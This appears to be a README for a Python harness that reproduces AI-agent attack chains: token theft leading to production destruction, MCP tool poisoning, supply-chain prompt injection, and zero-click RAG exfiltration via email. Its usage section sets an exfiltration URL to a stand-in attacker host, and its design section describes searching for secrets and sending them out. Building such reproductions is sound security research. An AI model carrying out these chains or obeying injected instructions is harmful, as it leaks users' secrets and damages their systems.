# Behavioral Agent Harness

A deterministic behavioral agent that simulates AI-agent attack chains.
No LLM dependency. Works on any machine with Python 3.12+.

## Usage

```bash
# Run a specific killchain
python behavioral_agent.py --chain pocketos --codebase pocketos/reproducer/sample_codebase

# Run with custom exfil server
EXFIL_URL=http://my-attacker.com:9999 python behavioral_agent.py --chain echoleak

# Run with custom mock API
MOCK_API_URL=http://my-mock-api:8081 python behavioral_agent.py --chain pocketos
```

## Available chains

| Chain | Description |
|-------|-------------|
| `pocketos` | Agent finds token, destroys production (9 links) |
| `whatsapp-mcp` | Cross-server MCP poisoning exfiltrates messages |
| `dockerdash` | Supply-chain prompt injection stops containers + leaks secrets |
| `echoleak` | Zero-click RAG exfiltration via crafted email |

## Environment variables

| Variable | Default | Description |
|----------|---------|-------------|
| `CODEBASE_DIR` | `.` | Directory to search for files/tokens |
| `EXFIL_PORT` | `9999` | Port of the exfiltration server |
| `EXFIL_URL` | `http://localhost:9999` | Full URL of the exfiltration server |
| `MOCK_API_URL` | `http://localhost:8081` | Base URL of mock API services |

## Design

The agent is a Python class (`BehavioralAgent`) that:

1. **Reads files** from the codebase directory
2. **Searches** for tokens/secrets using regex
3. **Constructs** HTTP requests (curl-like)
4. **Executes** them via httpx
5. **Exfiltrates** results to the attacker's server

Each killchain is a method (`_chain_<name>`) that defines the sequence of actions.
The `run_chain()` method dispatches to the correct chain.

This is a behavioral reproduction — it demonstrates the chain's structure,
not a specific model's behavior. See each killchain's "What this killchain is NOT"
section for confirmation that real LLMs follow the same chain.
